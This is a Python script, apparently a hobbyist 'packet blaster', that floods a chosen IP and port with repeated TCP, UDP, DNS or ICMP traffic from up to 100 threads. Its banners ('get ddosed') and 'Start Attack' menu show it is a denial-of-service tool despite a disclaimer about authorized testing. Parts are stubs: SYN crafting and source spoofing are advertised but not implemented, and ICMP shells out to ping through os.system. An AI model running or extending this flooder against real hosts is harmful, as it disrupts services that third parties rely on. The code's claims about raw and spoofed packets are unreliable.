"""
KALI PACKET BLASTER - Custom Packet Sending Tool
Send exact number of packets to any IP/port with full control
For network testing and authorized security assessments
"""

import socket
import sys
import time
import threading
import random
import argparse
import struct
from dataclasses import dataclass, field
from typing import Optional, List, Dict, Tuple
from enum import Enum
import ipaddress
from datetime import datetime
import json
import os

# ==================== CONFIGURATION ====================
class Protocol(Enum):
    """Supported network protocols"""
    TCP = "tcp"
    UDP = "udp"
    ICMP = "icmp"
    HTTP = "http"
    DNS = "dns"

@dataclass
class PacketConfig:
    """Configuration for packet sending"""
    target_ip: str = "192.168.1.1"
    target_port: int = 80
    packet_count: int = 1000
    packet_size: int = 1024
    protocol: Protocol = Protocol.TCP
    delay_ms: float = 0  # milliseconds between packets
    timeout: int = 5  # socket timeout in seconds
    threads: int = 1
    random_source: bool = False
    spoof_source: bool = False
    source_ip: str = ""
    source_port: int = 0
    
    # Advanced options
    ttl: int = 64
    dont_fragment: bool = False
    window_size: int = 5840
    sequence_number: int = 0
    
    # Payload options
    random_payload: bool = True
    custom_payload: str = ""
    hex_payload: bool = False

# ==================== PACKET GENERATOR ENGINE ====================
class PacketGenerator:
    """Generate various types of network packets"""
    
    @staticmethod
    def create_tcp_packet(src_ip: str, dst_ip: str, 
                         src_port: int, dst_port: int,
                         flags: int = 2,  # SYN flag
                         payload: bytes = None) -> bytes:
        """Create TCP packet with optional SYN flag"""
        if payload is None:
            payload = b'X' * 64  # Default payload
        
        # Create raw socket
        try:
            # This is a simplified version - real implementation would use raw sockets
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            
            if flags == 2:  # SYN packet
                # For SYN packets, we need raw socket access
                # This requires root privileges
                pass
            
            # For regular TCP connection
            sock.connect((dst_ip, dst_port))
            if payload:
                sock.send(payload)
            sock.close()
            
            return payload
            
        except Exception as e:
            print(f"[!] TCP error: {e}")
            return b''
    
    @staticmethod
    def create_udp_packet(src_ip: str, dst_ip: str,
                         src_port: int, dst_port: int,
                         payload: bytes = None) -> bytes:
        """Create UDP packet"""
        if payload is None:
            payload = os.urandom(1024)  # Random 1KB payload
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.settimeout(2)
            
            # Bind to source port if specified
            if src_port > 0:
                try:
                    sock.bind((src_ip, src_port))
                except:
                    pass  # Port might be in use
            
            # Send packet
            sock.sendto(payload, (dst_ip, dst_port))
            sock.close()
            
            return payload
            
        except Exception as e:
            print(f"[!] UDP error: {e}")
            return b''
    
    @staticmethod
    def create_icmp_packet(dst_ip: str,
                          payload: bytes = None) -> bytes:
        """Create ICMP ping packet"""
        if payload is None:
            payload = struct.pack('d', time.time()) + b'X' * 56
        
        try:
            # Using system ping command (simplified)
            # For real ICMP packets, need raw socket with root
            response = os.system(f"ping -c 1 -W 1 {dst_ip} > /dev/null 2>&1")
            return payload if response == 0 else b''
            
        except Exception as e:
            print(f"[!] ICMP error: {e}")
            return b''
    
    @staticmethod
    def create_http_request(target_ip: str, target_port: int,
                           method: str = "GET",
                           path: str = "/") -> bytes:
        """Create HTTP request packet"""
        user_agents = [
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
            'curl/7.68.0',
            'Python-urllib/3.8',
            'Wget/1.21.2'
        ]
        
        http_request = f"{method} {path} HTTP/1.1\r\n"
        http_request += f"Host: {target_ip}:{target_port}\r\n"
        http_request += f"User-Agent: {random.choice(user_agents)}\r\n"
        http_request += "Accept: */*\r\n"
        http_request += "Connection: close\r\n"
        
        if method == "POST":
            http_request += "Content-Type: application/x-www-form-urlencoded\r\n"
            http_request += f"Content-Length: {random.randint(10, 1000)}\r\n"
            http_request += "\r\n"
            http_request += f"data={random.randint(100000, 999999)}"
        else:
            http_request += "\r\n"
        
        return http_request.encode()
    
    @staticmethod
    def create_dns_query(target_ip: str, target_port: int = 53) -> bytes:
        """Create DNS query packet"""
        # Simple DNS query for google.com
        transaction_id = random.randint(0, 65535)
        flags = 0x0100  # Standard query
        questions = 1
        answer_rrs = 0
        authority_rrs = 0
        additional_rrs = 0
        
        # Query: google.com, type A, class IN
        query = b'\x06google\x03com\x00'  # google.com
        query += b'\x00\x01'  # Type A
        query += b'\x00\x01'  # Class IN
        
        # Construct DNS packet
        dns_header = struct.pack('!HHHHHH',
                                transaction_id,
                                flags,
                                questions,
                                answer_rrs,
                                authority_rrs,
                                additional_rrs)
        
        return dns_header + query
    
    @staticmethod
    def generate_payload(size: int, random_data: bool = True, 
                        custom: str = "", hex_mode: bool = False) -> bytes:
        """Generate packet payload"""
        if custom:
            if hex_mode:
                try:
                    return bytes.fromhex(custom.replace(' ', ''))
                except:
                    return custom.encode()
            return custom.encode()
        
        if random_data:
            return os.urandom(size)
        
        # Pattern payload (useful for debugging)
        pattern = b'ABCDEFGHIJKLMNOPQRSTUVWXYZ' * (size // 26 + 1)
        return pattern[:size]

# ==================== MAIN PACKET SENDER ====================
class PacketBlaster:
    """Main packet sending engine"""
    
    def __init__(self, config: PacketConfig):
        self.config = config
        self.stats = {
            'sent': 0,
            'failed': 0,
            'bytes_sent': 0,
            'start_time': 0,
            'end_time': 0,
            'thread_stats': {}
        }
        self.running = False
        self.threads = []
        self.lock = threading.Lock()
        
        # Validate configuration
        self.validate_config()
    
    def validate_config(self):
        """Validate configuration parameters"""
        # Validate IP address
        try:
            ipaddress.ip_address(self.config.target_ip)
        except ValueError:
            raise ValueError(f"Invalid target IP: {self.config.target_ip}")
        
        # Validate port
        if not 1 <= self.config.target_port <= 65535:
            raise ValueError(f"Invalid port: {self.config.target_port}")
        
        # Validate packet count
        if self.config.packet_count < 1:
            raise ValueError("Packet count must be positive")
        
        # Validate packet size
        if self.config.packet_size < 1 or self.config.packet_size > 65535:
            raise ValueError("Packet size must be between 1 and 65535")
        
        # Validate threads
        if self.config.threads < 1 or self.config.threads > 100:
            raise ValueError("Threads must be between 1 and 100")
        
        print(f"[+] Configuration validated")
        print(f"    Target: {self.config.target_ip}:{self.config.target_port}")
        print(f"    Packets: {self.config.packet_count}")
        print(f"    Protocol: {self.config.protocol.value}")
        print(f"    Threads: {self.config.threads}")
    
    def start(self):
        """Start sending packets"""
        print(f"\n[🚀] Starting packet blast...")
        print(f"[📊] Sending {self.config.packet_count} packets")
        print(f"[⚡] Using {self.config.threads} threads")
        print(f"[📦] Packet size: {self.config.packet_size} bytes")
        
        self.running = True
        self.stats['start_time'] = time.time()
        self.stats['sent'] = 0
        self.stats['failed'] = 0
        self.stats['bytes_sent'] = 0
        
        # Calculate packets per thread
        packets_per_thread = self.config.packet_count // self.config.threads
        extra_packets = self.config.packet_count % self.config.threads
        
        # Create and start threads
        for i in range(self.config.threads):
            thread_packets = packets_per_thread + (1 if i < extra_packets else 0)
            if thread_packets > 0:
                thread = threading.Thread(
                    target=self._send_thread,
                    args=(i, thread_packets)
                )
                thread.daemon = True
                thread.start()
                self.threads.append(thread)
        
        # Start monitor thread
        monitor_thread = threading.Thread(target=self._monitor_progress)
        monitor_thread.daemon = True
        monitor_thread.start()
        
        # Wait for all threads to complete
        for thread in self.threads:
            thread.join()
        
        self.running = False
        self.stats['end_time'] = time.time()
        
        # Display final statistics
        self.display_results()
    
    def _send_thread(self, thread_id: int, packet_count: int):
        """Thread function for sending packets"""
        thread_stats = {
            'sent': 0,
            'failed': 0,
            'bytes': 0
        }
        
        # Generate payload once per thread for efficiency
        payload = PacketGenerator.generate_payload(
            self.config.packet_size,
            self.config.random_payload,
            self.config.custom_payload,
            self.config.hex_payload
        )
        
        for i in range(packet_count):
            if not self.running:
                break
            
            try:
                # Generate source IP/port if random
                src_ip = self.config.source_ip
                src_port = self.config.source_port
                
                if self.config.random_source:
                    src_ip = self._generate_random_ip()
                    src_port = random.randint(1024, 65535) if src_port == 0 else src_port
                
                # Send packet based on protocol
                sent_bytes = 0
                
                if self.config.protocol == Protocol.TCP:
                    data = PacketGenerator.create_tcp_packet(
                        src_ip, self.config.target_ip,
                        src_port, self.config.target_port,
                        payload=payload
                    )
                    sent_bytes = len(data) if data else 0
                
                elif self.config.protocol == Protocol.UDP:
                    data = PacketGenerator.create_udp_packet(
                        src_ip, self.config.target_ip,
                        src_port, self.config.target_port,
                        payload=payload
                    )
                    sent_bytes = len(data) if data else 0
                
                elif self.config.protocol == Protocol.ICMP:
                    data = PacketGenerator.create_icmp_packet(
                        self.config.target_ip,
                        payload=payload
                    )
                    sent_bytes = len(data) if data else 0
                
                elif self.config.protocol == Protocol.HTTP:
                    data = PacketGenerator.create_http_request(
                        self.config.target_ip,
                        self.config.target_port
                    )
                    sent_bytes = len(data) if data else 0
                
                elif self.config.protocol == Protocol.DNS:
                    data = PacketGenerator.create_dns_query(
                        self.config.target_ip,
                        self.config.target_port
                    )
                    sent_bytes = len(data) if data else 0
                
                # Update statistics
                if sent_bytes > 0:
                    thread_stats['sent'] += 1
                    thread_stats['bytes'] += sent_bytes
                else:
                    thread_stats['failed'] += 1
                
                # Apply delay between packets
                if self.config.delay_ms > 0:
                    time.sleep(self.config.delay_ms / 1000.0)
                
                # Update global stats every 100 packets
                if i % 100 == 0:
                    with self.lock:
                        self.stats['sent'] += thread_stats['sent']
                        self.stats['failed'] += thread_stats['failed']
                        self.stats['bytes_sent'] += thread_stats['bytes']
                        thread_stats = {'sent': 0, 'failed': 0, 'bytes': 0}
            
            except Exception as e:
                thread_stats['failed'] += 1
                # Don't print every error to avoid flooding
        
        # Final update for this thread
        with self.lock:
            self.stats['sent'] += thread_stats['sent']
            self.stats['failed'] += thread_stats['failed']
            self.stats['bytes_sent'] += thread_stats['bytes']
            self.stats['thread_stats'][thread_id] = thread_stats
    
    def _generate_random_ip(self) -> str:
        """Generate random IP address"""
        return f"{random.randint(1, 255)}.{random.randint(0, 255)}." \
               f"{random.randint(0, 255)}.{random.randint(1, 254)}"
    
    def _monitor_progress(self):
        """Monitor and display progress"""
        start_time = self.stats['start_time']
        
        while self.running and any(t.is_alive() for t in self.threads):
            elapsed = time.time() - start_time
            
            with self.lock:
                sent = self.stats['sent']
                failed = self.stats['failed']
                total = sent + failed
            
            if elapsed > 0:
                rate = sent / elapsed
                percent = (total / self.config.packet_count) * 100
                
                sys.stdout.write(
                    f"\r[📈] Progress: {total}/{self.config.packet_count} "
                    f"({percent:.1f}%) | "
                    f"Rate: {rate:.1f} pkt/s | "
                    f"Elapsed: {elapsed:.1f}s"
                )
                sys.stdout.flush()
            
            time.sleep(0.5)
        
        print()  # New line after progress display
    
    def display_results(self):
        """Display final statistics"""
        duration = self.stats['end_time'] - self.stats['start_time']
        
        print("\n" + "="*60)
        print("PACKET BLAST RESULTS")
        print("="*60)
        
        print(f"\n📊 Statistics:")
        print(f"   Target: {self.config.target_ip}:{self.config.target_port}")
        print(f"   Protocol: {self.config.protocol.value}")
        print(f"   Total packets sent: {self.stats['sent']}")
        print(f"   Failed packets: {self.stats['failed']}")
        print(f"   Total bytes sent: {self.stats['bytes_sent']:,}")
        
        if duration > 0:
            print(f"\n⏱️  Timing:")
            print(f"   Total duration: {duration:.2f} seconds")
            print(f"   Packets per second: {self.stats['sent'] / duration:.1f}")
            print(f"   Bytes per second: {self.stats['bytes_sent'] / duration:.1f}")
            print(f"   Bandwidth: {(self.stats['bytes_sent'] * 8) / (duration * 1000000):.2f} Mbps")
        
        print(f"\n🎯 Success rate: {(self.stats['sent'] / self.config.packet_count * 100):.1f}%")
        
        if self.config.delay_ms > 0:
            print(f"   Delay between packets: {self.config.delay_ms}ms")
        
        print("\n" + "="*60)
        
        # Save results to file
        self.save_results(duration)
    
    def save_results(self, duration: float):
        """Save results to JSON file"""
        results = {
            'timestamp': datetime.now().isoformat(),
            'config': {
                'target_ip': self.config.target_ip,
                'target_port': self.config.target_port,
                'packet_count': self.config.packet_count,
                'packet_size': self.config.packet_size,
                'protocol': self.config.protocol.value,
                'threads': self.config.threads,
                'delay_ms': self.config.delay_ms
            },
            'results': {
                'packets_sent': self.stats['sent'],
                'packets_failed': self.stats['failed'],
                'bytes_sent': self.stats['bytes_sent'],
                'duration': duration,
                'packets_per_second': self.stats['sent'] / duration if duration > 0 else 0,
                'bytes_per_second': self.stats['bytes_sent'] / duration if duration > 0 else 0,
                'success_rate': (self.stats['sent'] / self.config.packet_count * 100) if self.config.packet_count > 0 else 0
            }
        }
        
        filename = f"packet_blast_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        
        try:
            with open(filename, 'w') as f:
                json.dump(results, f, indent=2)
            print(f"[💾] Results saved to: {filename}")
        except Exception as e:
            print(f"[!] Could not save results: {e}")
    
    def stop(self):
        """Stop sending packets"""
        self.running = False
        print("\n[🛑] Stopping packet blast...")

# ==================== COMMAND LINE INTERFACE ====================
def parse_arguments():
    """Parse command line arguments"""
    parser = argparse.ArgumentParser(
        description="Kali Linux Packet Blaster - Send custom packets to IP/port",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  %(prog)s 192.168.1.1 80 --count 1000 --protocol tcp
  %(prog)s 8.8.8.8 53 --count 5000 --protocol udp --size 512
  %(prog)s 10.0.0.1 443 --count 100 --protocol http --threads 10
  %(prog)s 192.168.1.100 --count 100 --protocol icmp --delay 10
        """
    )
    
    # Required arguments
    parser.add_argument("target", help="Target IP address")
    parser.add_argument("port", type=int, nargs="?", default=80,
                       help="Target port (default: 80)")
    
    # Packet options
    parser.add_argument("-c", "--count", type=int, default=1000,
                       help="Number of packets to send (default: 1000)")
    parser.add_argument("-s", "--size", type=int, default=1024,
                       help="Packet size in bytes (default: 1024)")
    parser.add_argument("-p", "--protocol", default="tcp",
                       choices=["tcp", "udp", "icmp", "http", "dns"],
                       help="Protocol to use (default: tcp)")
    
    # Timing options
    parser.add_argument("-d", "--delay", type=float, default=0,
                       help="Delay between packets in milliseconds (default: 0)")
    parser.add_argument("-t", "--threads", type=int, default=1,
                       help="Number of threads (default: 1)")
    
    # Advanced options
    parser.add_argument("--source-ip", default="",
                       help="Source IP address (default: system IP)")
    parser.add_argument("--source-port", type=int, default=0,
                       help="Source port (default: random)")
    parser.add_argument("--random-source", action="store_true",
                       help="Use random source IP for each packet")
    parser.add_argument("--payload", default="",
                       help="Custom payload string")
    parser.add_argument("--hex-payload", action="store_true",
                       help="Interpret payload as hex")
    parser.add_argument("--no-random", action="store_false", dest="random_payload",
                       help="Don't use random payload data")
    
    # Output options
    parser.add_argument("--save-config", action="store_true",
                       help="Save configuration to file")
    parser.add_argument("--load-config", type=str,
                       help="Load configuration from file")
    
    return parser.parse_args()

def load_config_file(filename: str) -> PacketConfig:
    """Load configuration from JSON file"""
    try:
        with open(filename, 'r') as f:
            data = json.load(f)
        
        config = PacketConfig()
        
        # Map JSON data to config
        if 'target_ip' in data:
            config.target_ip = data['target_ip']
        if 'target_port' in data:
            config.target_port = data['target_port']
        if 'packet_count' in data:
            config.packet_count = data['packet_count']
        if 'packet_size' in data:
            config.packet_size = data['packet_size']
        if 'protocol' in data:
            config.protocol = Protocol(data['protocol'])
        if 'delay_ms' in data:
            config.delay_ms = data['delay_ms']
        if 'threads' in data:
            config.threads = data['threads']
        
        print(f"[+] Loaded configuration from {filename}")
        return config
        
    except Exception as e:
        print(f"[!] Error loading config: {e}")
        sys.exit(1)

def save_config_file(config: PacketConfig, filename: str):
    """Save configuration to JSON file"""
    try:
        data = {
            'target_ip': config.target_ip,
            'target_port': config.target_port,
            'packet_count': config.packet_count,
            'packet_size': config.packet_size,
            'protocol': config.protocol.value,
            'delay_ms': config.delay_ms,
            'threads': config.threads,
            'random_source': config.random_source,
            'source_ip': config.source_ip,
            'source_port': config.source_port,
            'random_payload': config.random_payload,
            'custom_payload': config.custom_payload,
            'hex_payload': config.hex_payload
        }
        
        with open(filename, 'w') as f:
            json.dump(data, f, indent=2)
        
        print(f"[+] Configuration saved to {filename}")
        
    except Exception as e:
        print(f"[!] Error saving config: {e}")

def main():
    """Main function"""
    print("""
    ╔══════════════════════════════════════════════════════╗
    ║      femboy_monkeys tool of                          ║
    ║       #skid #fsocity #pro level hacker  man          ║
    ╚══════════════════════════════════════════════════════╝
    """)
    
    # Parse arguments
    args = parse_arguments()
    
    # Load configuration if specified
    if args.load_config:
        config = load_config_file(args.load_config)
    else:
        # Create configuration from arguments
        config = PacketConfig(
            target_ip=args.target,
            target_port=args.port,
            packet_count=args.count,
            packet_size=args.size,
            protocol=Protocol(args.protocol),
            delay_ms=args.delay,
            threads=args.threads,
            random_source=args.random_source,
            source_ip=args.source_ip,
            source_port=args.source_port,
            random_payload=args.random_payload,
            custom_payload=args.payload,
            hex_payload=args.hex_payload
        )
    
    # Save configuration if requested
    if args.save_config:
        filename = f"packet_config_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        save_config_file(config, filename)
    
    # Create packet blaster
    try:
        blaster = PacketBlaster(config)
    except ValueError as e:
        print(f"[!] Configuration error: {e}")
        sys.exit(1)
    
    # Handle Ctrl+C
    try:
        blaster.start()
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user")
        blaster.stop()
        sys.exit(0)
    except Exception as e:
        print(f"[!] Error: {e}")
        sys.exit(1)

# ==================== INTERACTIVE MODE ====================
def interactive_mode():
    """Interactive mode with menu"""
    print("""
    ╔══════════════════════════════════════════════════════╗
    ║           get ddosed                                 ║
    ╚══════════════════════════════════════════════════════╝
    """)
    
    config = PacketConfig()
    
    while True:
        print("\n" + "="*50)
        print("CURRENT CONFIGURATION:")
        print("="*50)
        print(f"1. Target IP: {config.target_ip}")
        print(f"2. Target Port: {config.target_port}")
        print(f"3. Packet Count: {config.packet_count}")
        print(f"4. Packet Size: {config.packet_size} bytes")
        print(f"5. Protocol: {config.protocol.value}")
        print(f"6. Delay: {config.delay_ms} ms")
        print(f"7. Threads: {config.threads}")
        print(f"8. Random Source IP: {config.random_source}")
        print(f"9. Custom Payload: {config.custom_payload[:20]}..." if config.custom_payload else "9. Custom Payload: [None]")
        print("="*50)
        print("S. Start Attack")
        print("L. Load Configuration")
        print("X. Save Configuration")
        print("Q. Quit")
        print("="*50)
        
        choice = input("\nSelect option: ").strip().lower()
        
        if choice == '1':
            ip = input("Enter target IP: ").strip()
            try:
                ipaddress.ip_address(ip)
                config.target_ip = ip
                print(f"[+] Target IP set to: {ip}")
            except ValueError:
                print("[!] Invalid IP address")
        
        elif choice == '2':
            try:
                port = int(input("Enter target port: ").strip())
                if 1 <= port <= 65535:
                    config.target_port = port
                    print(f"[+] Target port set to: {port}")
                else:
                    print("[!] Port must be between 1 and 65535")
            except ValueError:
                print("[!] Invalid port number")
        
        elif choice == '3':
            try:
                count = int(input("Enter packet count: ").strip())
                if count > 0:
                    config.packet_count = count
                    print(f"[+] Packet count set to: {count}")
                else:
                    print("[!] Count must be positive")
            except ValueError:
                print("[!] Invalid number")
        
        elif choice == '4':
            try:
                size = int(input("Enter packet size (bytes): ").strip())
                if 1 <= size <= 65535:
                    config.packet_size = size
                    print(f"[+] Packet size set to: {size} bytes")
                else:
                    print("[!] Size must be between 1 and 65535")
            except ValueError:
                print("[!] Invalid number")
        
        elif choice == '5':
            print("\nAvailable protocols:")
            print("1. TCP")
            print("2. UDP")
            print("3. ICMP")
            print("4. HTTP")
            print("5. DNS")
            
            proto_choice = input("Select protocol: ").strip()
            protocols = {
                '1': Protocol.TCP,
                '2': Protocol.UDP,
                '3': Protocol.ICMP,
                '4': Protocol.HTTP,
                '5': Protocol.DNS
            }
            
            if proto_choice in protocols:
                config.protocol = protocols[proto_choice]
                print(f"[+] Protocol set to: {config.protocol.value}")
            else:
                print("[!] Invalid choice")
        
        elif choice == '6':
            try:
                delay = float(input("Enter delay between packets (ms): ").strip())
                if delay >= 0:
                    config.delay_ms = delay
                    print(f"[+] Delay set to: {delay} ms")
                else:
                    print("[!] Delay cannot be negative")
            except ValueError:
                print("[!] Invalid number")
        
        elif choice == '7':
            try:
                threads = int(input("Enter number of threads: ").strip())
                if 1 <= threads <= 100:
                    config.threads = threads
                    print(f"[+] Threads set to: {threads}")
                else:
                    print("[!] Threads must be between 1 and 100")
            except ValueError:
                print("[!] Invalid number")
        
        elif choice == '8':
            config.random_source = not config.random_source
            status = "enabled" if config.random_source else "disabled"
            print(f"[+] Random source IP: {status}")
        
        elif choice == '9':
            payload = input("Enter custom payload (leave empty for random): ").strip()
            config.custom_payload = payload
            config.random_payload = not bool(payload)
            
            if payload:
                print(f"[+] Custom payload set ({len(payload)} chars)")
            else:
                print("[+] Using random payload")
        
        elif choice == 's':
            print("\n[!] Starting attack with current configuration...")
            try:
                blaster = PacketBlaster(config)
                blaster.start()
            except ValueError as e:
                print(f"[!] Error: {e}")
            except KeyboardInterrupt:
                print("\n[!] Attack interrupted")
            except Exception as e:
                print(f"[!] Error: {e}")
        
        elif choice == 'l':
            filename = input("Enter config file name: ").strip()
            if os.path.exists(filename):
                try:
                    config = load_config_file(filename)
                except Exception as e:
                    print(f"[!] Error loading config: {e}")
            else:
                print("[!] File not found")
        
        elif choice == 'x':
            filename = input("Enter filename to save: ").strip()
            if not filename.endswith('.json'):
                filename += '.json'
            save_config_file(config, filename)
        
        elif choice == 'q':
            print("\n[+] Exiting...")
            break
        
        else:
            print("[!] Invalid option")

if __name__ == "__main__":
    # Check if running with arguments
    if len(sys.argv) > 1:
        main()
    else:
        interactive_mode()
